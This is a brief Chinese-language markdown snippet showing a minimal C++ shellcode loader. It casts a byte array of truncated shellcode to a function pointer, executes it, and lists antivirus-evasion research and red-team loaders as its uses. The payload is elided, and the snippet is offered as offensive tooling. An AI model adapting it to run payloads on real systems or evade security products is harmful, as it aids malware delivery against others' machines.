# 简易 Shellcode Loader（C++）

## 示例代码
```cpp
unsigned char sc[] = "\xfc\x48\x83...";
int (*func)();
func = (int (*)())sc;
func();
```

## 用途
- 免杀研究
- 红队定制 Loader